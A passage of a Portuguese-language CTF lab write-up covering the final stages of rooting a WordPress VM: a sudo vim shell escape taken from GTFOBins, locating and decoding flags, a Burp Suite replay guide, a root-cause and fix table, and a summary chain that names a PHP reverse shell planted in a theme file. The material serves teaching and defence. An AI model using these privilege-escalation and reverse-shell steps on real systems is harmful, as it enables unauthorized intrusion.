Esta é a peça final do quebra-cabeça: `c0ldd` pode executar **como root**, através do `sudo`, três binários específicos: `/usr/bin/vim`, `/bin/chmod` e `/usr/bin/ftp`. Isso é uma configuração de `/etc/sudoers` que concede privilégio elevado a binários específicos — a intenção provável era permitir que `c0ldd` editasse arquivos de configuração do sistema (`vim`) ou ajustasse permissões (`chmod`) sem ser root completo. **O problema:** vários binários de uso geral, incluindo editores de texto como `vim`, têm funcionalidades internas (como executar comandos de shell a partir de dentro do editor) que **não são desabilitadas** só porque foram invocados via `sudo` — e isso vira um escape de privilégio completo.

### Decisão tomada

Vim é um dos binários mais conhecidos na comunidade de segurança ofensiva por esse tipo de escape — vou consultar o GTFOBins (catálogo de escapes conhecidos para binários Unix comuns) e aplicar a técnica documentada.

---

## Fase 11 — Escalação de privilégio via `sudo vim` (GTFOBins)

### Conceito, explicado do zero

**GTFOBins** é um projeto colaborativo (site: gtfobins.github.io) que cataloga binários Unix legítimos e comuns (não malware, não exploits — ferramentas do dia a dia como `vim`, `find`, `less`, `cp`) que podem ser abusados para **burlar restrições de segurança locais** quando o usuário tem alguma permissão elevada sobre eles (SUID, `sudo`, capabilities). A lógica por trás do `vim` especificamente: o Vim tem um modo de comando interno (acessado com `:`) que permite, entre outras coisas, **executar comandos de shell arbitrários** através da sintaxe `:!comando`. Se o Vim está rodando como root (porque foi invocado via `sudo`), o comando de shell disparado a partir de dentro dele **também roda como root** — o `sudo` não tem como impedir isso, porque só controla a *invocação* do binário, não o que o binário faz depois de já estar rodando.

**Referência:** https://gtfobins.github.io/gtfobins/vim/#sudo

### O que fazer

```bash
printf "sudo vim -c ':!/bin/sh'\n" > /tmp/fifo_in
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `sudo vim` | Invoca o Vim através do `sudo` | `c0ldd` já tem permissão NOPASSWD/confirmada para rodar `/usr/bin/vim` como root (Fase 10) |
| `-c ':!/bin/sh'` | A flag `-c` do Vim executa um comando do modo `:` (modo Ex/linha de comando) **imediatamente na inicialização**, antes mesmo de mostrar a tela normal de edição | Em vez de abrir o Vim e digitar manualmente `:!/bin/sh` depois, passamos isso já pronto na linha de comando — útil para automação |
| `:!/bin/sh` (dentro do Vim) | O `:!` é a sintaxe do Vim para "executar um comando externo de shell e voltar ao editor depois"; aqui o "comando" é `/bin/sh`, que é ele mesmo um interpretador de shell interativo | Como o processo pai (Vim) está rodando como root, o `/bin/sh` filho herda esse mesmo privilégio — só que em vez de retornar ao Vim rapidamente, ficamos "presos" dentro dessa shell interativa, que é exatamente o que queremos |

### Saída obtida

```
Usando ' por defectoansi'
:!/bin/sh
#
```

### O que observar

O prompt mudou de `$` (indicador convencional de shell de usuário comum) para `#` (indicador convencional de shell **root**) — esse é o primeiro sinal visual de sucesso. Confirmo formalmente a seguir.

### O que fazer

```bash
printf "id\n" > /tmp/fifo_in
```

### Saída obtida

```
# id
uid=0(root) gid=0(root) grupos=0(root)
```

### O que observar

`uid=0(root)` — confirmado, sou root. A cadeia completa (senha fraca → RCE via WordPress → reuso de credencial → GTFOBins) chegou ao nível máximo de privilégio no sistema.

### Decisão tomada

Com privilégio de root confirmado, resta localizar e ler as flags do lab.

---

## Fase 12 — Captura das flags

### Hipótese/Objetivo

Labs de CTF quase sempre têm arquivos de "flag" espalhados em locais não óbvios do sistema de arquivos (às vezes no home do usuário comprometido, às vezes só acessível como root). Antes de tentar ler qualquer arquivo específico "no escuro", uso `find` para **descobrir** os caminhos reais — nunca supor o nome/local de antemão.

### O que fazer

```bash
printf "find / -iname '*flag*' -o -iname 'proof.txt' -o -iname 'local.txt' -o -iname 'root.txt' -o -iname 'user.txt' 2>/dev/null\n" > /tmp/fifo_in
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `find /` | Busca recursivamente a partir da raiz do sistema de arquivos (`/`) | Não sabemos onde as flags estão, então cobrimos tudo |
| `-iname '*flag*'` | Procura por nomes de arquivo contendo "flag" (case-insensitive, `-i`), com curinga `*` antes e depois (qualquer coisa antes/depois da palavra) | Cobre variações como `myflag.txt`, `FLAG1.txt` etc. |
| `-o` | Operador lógico "OU" entre critérios de busca do `find` | Permite combinar vários nomes candidatos numa única passada pelo sistema de arquivos, em vez de rodar `find` várias vezes |
| `-iname 'proof.txt'`, `'local.txt'`, `'root.txt'`, `'user.txt'` | Nomes de arquivo específicos e conhecidos de convenções comuns de CTF/OffSec | Diferentes plataformas usam convenções diferentes (`user.txt`/`root.txt` é comum em HTB; `local.txt`/`proof.txt` é comum em labs estilo OffSec) — cobrir ambas garante que não perco a flag por supor a convenção errada |
| `2>/dev/null` | Descarta mensagens de erro (`2` = descritor de erro padrão) redirecionando-as para `/dev/null` (um "buraco negro" que descarta tudo escrito nele) | Uma busca em `/` inteiro gera centenas de erros de "permissão negada" em pastas de outros processos/usuários — isso poluiria a saída sem agregar nada útil |

### Saída obtida

```
/root/root.txt
/root/proof.txt
/home/c0ldd/user.txt
/home/c0ldd/local.txt
```

### O que observar

Quatro arquivos candidatos encontrados — dois no home de `c0ldd` (acessíveis mesmo sem ser root) e dois em `/root/` (só acessíveis agora que temos privilégio root). Antes de ler, note: **nunca assumir pelo nome do arquivo o que ele contém** — vou ler o conteúdo de todos.

### O que fazer

```bash
printf "cat /root/root.txt /root/proof.txt /home/c0ldd/user.txt /home/c0ldd/local.txt\n" > /tmp/fifo_in
```

### Saída obtida

```
wqFGZWxpY2lkYWRlcywgbcOhcXVpbmEgY29tcGxldGFkYSE=
4cc053780f71b32ecfe0c0a317053e61
RmVsaWNpZGFkZXMsIHByaW1lciBuaXZlbCBjb25zZWd1aWРvIQ==
4668cfb169b2cc53b662d01137f23994
```

### O que observar

Duas das quatro saídas (`root.txt` e `user.txt`) não são texto legível diretamente — terminam com `=` e têm o "visual" característico de **Base64** (um esquema de codificação que representa dados binários/texto usando apenas 64 caracteres seguros para transporte em texto puro; não é criptografia, é só uma transformação reversível). As outras duas (`proof.txt` e `local.txt`) já são hashes hexadecimais em texto puro, prontos para conferência direta na plataforma do lab.

### Decisão tomada

Decodificar as duas strings em Base64 para confirmar o conteúdo real.

### O que fazer

```bash
echo "wqFGZWxpY2lkYWRlcywgbcOhcXVpbmEgY29tcGxldGFkYSE=" | base64 -d
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `echo "string"` | Imprime a string Base64 capturada | Fornece a entrada para o decodificador |
| `\| base64 -d` | `-d` (*decode*) instrui o utilitário `base64` a **decodificar** em vez de codificar (seu comportamento padrão sem essa flag seria codificar texto normal para Base64) | Precisamos ir na direção contrária: transformar o Base64 de volta em texto legível |

### Saída obtida

```
¡Felicidades, máquina completada!
```

### O que observar

Mensagem final em espanhol: "Parabéns, máquina completada!" — uma mensagem de vitória do autor do lab, não uma flag no formato hash. Isso é comum em labs desenhados como "história"/narrativa, em vez de puramente pontuação por hash.

### Resumo das flags capturadas

| Arquivo | Caminho | Conteúdo (decodificado quando aplicável) |
|---|---|---|
| root flag | `/root/root.txt` | `¡Felicidades, máquina completada!` (mensagem, decodificada de Base64) |
| proof | `/root/proof.txt` | `4cc053780f71b32ecfe0c0a317053e61` |
| user flag | `/home/c0ldd/user.txt` | `Felicidades, primer nivel conseguido!` (mensagem, decodificada de Base64) |
| local | `/home/c0ldd/local.txt` | `4668cfb169b2cc53b662d01137f23994` |

---

## Alternativa visual com Burp Suite

> **Não executado nesta máquina — alternativa didática.** Toda a exploração desta sessão foi feita via `curl`/linha de comando. A descrição abaixo é um guia de como reproduzir e estudar visualmente os mesmos passos usando o Burp Suite (disponível no Kali), útil para quem prefere inspecionar/manipular requisições HTTP numa interface gráfica em vez de montar comandos `curl` manualmente.

**Objetivo do Burp Suite:** é um proxy de interceptação — ele se posiciona entre o navegador e o servidor, permitindo ver, pausar, editar e reenviar qualquer requisição HTTP antes dela chegar ao alvo. É a ferramenta padrão da indústria para testes de segurança web manuais.

Fluxo de reprodução:

1. **Configurar o proxy:** abrir Burp Suite → aba **Proxy** → **Intercept** → confirmar que está ouvindo em `127.0.0.1:8080` (padrão). Configurar o Firefox para usar esse proxy (Configurações → Rede → Proxy manual → `127.0.0.1:8080`), ou usar o FoxyProxy/o Chromium embutido do Burp.
2. **Login (Fase 6):** navegar até `http://192.168.147.239/wp-login.php`, preencher usuário `c0ldd` / senha `9876543210` e enviar. No **Proxy → HTTP history**, localizar a requisição `POST /wp-login.php` — nela, os campos do corpo (`log`, `pwd`, `wp-submit`) aparecem exatamente como os que montamos manualmente com `-d` no `curl`. O cabeçalho de resposta `Location: /wp-admin/` confirma sucesso, visível na aba **Response** → **Headers**.
3. **Editor de temas (Fase 7):** navegar até `Aparência → Editor de Temas`, selecionar `404.php`. Antes de clicar em "Atualizar arquivo", ativar o **Intercept** do Burp — a requisição capturada mostrará o campo `_wpnonce` com o valor atual da sessão (equivalente ao que extraímos via `grep` do HTML) e o campo `newcontent` com o código PHP a ser salvo. Usando o **Repeater** (botão direito → "Send to Repeater"), é possível editar o valor de `newcontent` manualmete, reenviar quantas vezes quiser, e observar a resposta sem precisar reconstruir o comando `curl` a cada tentativa.
4. **Gatilho do payload:** o acesso final a `http://192.168.147.239/wp-content/themes/twentyfifteen/404.php` (que dispara a execução) pode ser feito simplesmente colando a URL na barra de endereço do navegador — não há corpo de requisição especial, é um `GET` simples.
5. **Indicadores de sucesso/troubleshooting no Burp:** se o `newcontent` não for salvo, verificar na aba **Response** se veio um erro de nonce (mensagem "are you sure you want to do this?", típica de falha de CSRF do WordPress) — nesse caso, o nonce expirou e é preciso recarregar a página do editor para pegar um novo. Alterar **uma variável por vez** (por exemplo, só o payload, mantendo nonce e demais campos intactos) ajuda a isolar se o problema é de autenticação, de token, ou do próprio payload PHP.

---

## Causa raiz e correção

| Vulnerabilidade explorada | Causa raiz | Correção recomendada |
|---|---|---|
| Senha fraca do usuário WordPress `c0ldd` | Ausência de política de complexidade de senha; senha `9876543210` é uma sequência numérica trivial | Impor política de senha forte (comprimento mínimo, complexidade), habilitar autenticação de dois fatores (2FA) para contas de administrador |
| RCE via Editor de Temas do WordPress | Funcionalidade nativa do WP que permite qualquer administrador sobrescrever código PHP executável do servidor | Desabilitar a edição de arquivos pelo próprio WP-Admin (constante `DISALLOW_FILE_EDIT` em `wp-config.php`), e idealmente também `DISALLOW_FILE_MODS` para bloquear instalação de plugins/temas via painel |
| Credencial de banco de dados em texto puro em `wp-config.php` legível por `www-data` | Comportamento padrão/esperado do WordPress (a aplicação precisa ler essa senha para funcionar) — o risco real é o **reuso** dessa senha em outro contexto | Nunca reutilizar a mesma senha entre banco de dados, login de sistema operacional e outras contas; usar um cofre de segredos (vault) e senhas únicas geradas aleatoriamente por serviço |
| Reuso de senha entre MySQL e conta de sistema Linux (`c0ldd`) | Prática humana comum de conveniência, não uma falha técnica do software | Educação de segurança + políticas técnicas que rejeitem senha idêntica a outra já cadastrada no ambiente |
| `sudo` configurado para permitir `/usr/bin/vim` como root sem restrição | Entrada em `/etc/sudoers` concedendo binário de uso geral com escapes de shell conhecidos | Nunca conceder `sudo` irrestrito sobre editores de texto de uso geral; se a intenção é permitir edição de arquivos específicos, usar `sudoedit`/`visudo -f` com caminho de arquivo fixo, ou restringir via `rbash`/AppArmor, e sempre checar o binário contra o catálogo do GTFOBins antes de liberar via sudoers |

---

## Glossário

| Termo | Significado |
|---|---|
| **CTF** | *Capture The Flag* — competição/exercício de segurança ofensiva onde o objetivo é encontrar arquivos "flag" que provam o comprometimento de um sistema |
| **CMS** | *Content Management System* — sistema de gerenciamento de conteúdo (WordPress é um CMS) |
| **NSE** | *Nmap Scripting Engine* — motor de scripts do Nmap que automatiza tarefas de reconhecimento além da simples varredura de portas |
| **REST API** | Interface de programação baseada em requisições HTTP (GET/POST/etc.) que retorna dados estruturados (geralmente JSON), usada por aplicações modernas para expor funcionalidades |
| **Brute-force / força bruta** | Técnica de tentar sistematicamente muitas combinações (ex: senhas de uma wordlist) até encontrar uma que funcione |
| **Wordlist** | Lista de palavras/senhas candidatas usada em ataques de dicionário/força-bruta |
| **rockyou.txt** | Wordlist de senhas reais vazadas em 2009, amplamente usada como dicionário padrão em pentest |
| **Nonce** | *Number used once* — token único gerado pelo servidor para proteger formulários contra ataques CSRF; precisa ser enviado de volta exatamente como recebido |
| **CSRF** | *Cross-Site Request Forgery* — ataque que engana o navegador de um usuário autenticado a enviar uma requisição indesejada; nonces são uma das defesas contra isso |
| **RCE** | *Remote Code Execution* — execução remota de código: conseguir rodar comandos/código arbitrário no servidor alvo |
| **Reverse shell (shell reversa)** | Técnica em que o alvo abre uma conexão de saída até a máquina atacante, em vez do atacante se conectar diretamente ao alvo |
| **Listener** | Processo que fica "escutando"/aguardando uma conexão de rede de entrada (ex: `nc -lnvp`) |
| **`/dev/tcp/IP/PORTA`** | Recurso interno do Bash que trata uma conexão TCP como se fosse um arquivo, permitindo redirecionamento de entrada/saída diretamente para a rede |
| **FIFO / named pipe** | Arquivo especial que conecta um processo escritor a um processo leitor em tempo real, sem armazenar dados em disco |
| **EOF** | *End Of File* — sinal indicando que não há mais dados a ler de uma entrada |
| **PTY** | *Pseudo-teletype* — terminal virtual completo, necessário para programas que exigem interatividade real (ex: `sudo`, `vim`, edição de linha) |
| **TTY** | *Teletypewriter* — termo histórico para terminal; usado hoje para descrever a camada de interação texto entre usuário e shell |
| **`sudo`** | Utilitário que permite a um usuário autorizado executar comandos como outro usuário (tipicamente root), conforme regras definidas em `/etc/sudoers` |
| **`su`** | *Substitute user* — troca o usuário da sessão atual, autenticando com a senha do usuário de destino |
| **GTFOBins** | Catálogo colaborativo de binários Unix legítimos que podem ser abusados para escapar de restrições de segurança quando o usuário tem privilégio elevado sobre eles |
| **SUID** | *Set User ID* — bit de permissão que faz um binário rodar com o UID do dono do arquivo (frequentemente root), independente de quem o executou |
| **Movimento lateral** | Técnica de usar acesso/credencial obtida em um contexto para acessar outro contexto/conta dentro do mesmo ambiente |
| **Reuso de credencial** | Falha de segurança em que a mesma senha é usada em múltiplos sistemas/contas, permitindo que o comprometimento de um vaze para os outros |
| **Base64** | Esquema de codificação (não criptografia) que representa dados binários/texto usando 64 caracteres seguros para transporte em texto |
| **Heredoc** | Sintaxe do shell (`<< 'EOF' ... EOF`) para fornecer um bloco de texto multi-linha como entrada de um comando |
| **URL encoding (codificação percentual)** | Esquema que substitui caracteres especiais em URLs/formulários por sequências `%XX`, para evitar ambiguidade com caracteres reservados |

---

## Checklist final — o que sempre observar

- [ ] A VPN está conectada e a interface (`tun0`) tem IP antes de qualquer scan?
- [ ] Fiz o scan de **todas** as portas (`-p-`) antes de assumir que só as portas padrão estão abertas?
- [ ] Testei arquivos sensíveis/clássicos de CTF antes de partir para força bruta ou exploração pesada?
- [ ] Enumerei usuários válidos antes de tentar qualquer ataque de senha?
- [ ] Confirmei o nível de privilégio da conta comprometida antes de escolher a técnica de exploração?
- [ ] Inspecionei o HTML do formulário (nomes de campo, nonce) antes de montar a requisição manualmente?
- [ ] Rodei `sudo -l` como primeiro passo de toda pós-exploração?
- [ ] Se `sudo`/`su` reclamaram de TTY, lembrei de estabilizar a shell com `pty.spawn` antes de desistir do vetor?
- [ ] Chequei arquivos de configuração de aplicação (`wp-config.php` e equivalentes) em busca de credenciais reutilizáveis?
- [ ] Testei reuso de senha entre serviços (banco de dados → login de sistema) antes de partir para exploits mais complexos?
- [ ] Consultei o GTFOBins para qualquer binário liberado via `sudo`/SUID antes de tentar escrever um exploit customizado?
- [ ] Usei `find` para descobrir o caminho real das flags em vez de supor `user.txt`/`root.txt` por convenção?
- [ ] Li o conteúdo de **todas** as flags candidatas, sem assumir pelo nome do arquivo?

---

## Cadeia de exploração resumida

```
Recon (nmap -p- ​→ -sC -sV)
   └─▶ WordPress 4.1.31 identificado (porta 80) + SSH na 4512
        └─▶ wpscan --enumerate u → usernames: c0ldd, hugo, philip
             └─▶ wpscan brute-force + rockyou (5000 top) → c0ldd:9876543210
                  └─▶ login wp-login.php confirmado + acesso a theme-editor.php (admin)
                       └─▶ payload PHP reverse shell em 404.php do tema ativo
                            └─▶ shell www-data (nc + FIFO + tail -f)
                                 └─▶ sudo -l falha (sem TTY) → python3 pty.spawn corrige
                                      └─▶ wp-config.php vaza senha MySQL (c0ldd:cybersecurity)
                                           └─▶ su c0ldd + cybersecurity → reuso de senha bem-sucedido
                                                └─▶ sudo -l como c0ldd → vim/chmod/ftp liberados
                                                     └─▶ sudo vim -c ':!/bin/sh' (GTFOBins) → ROOT
                                                          └─▶ find + cat → flags capturadas
```

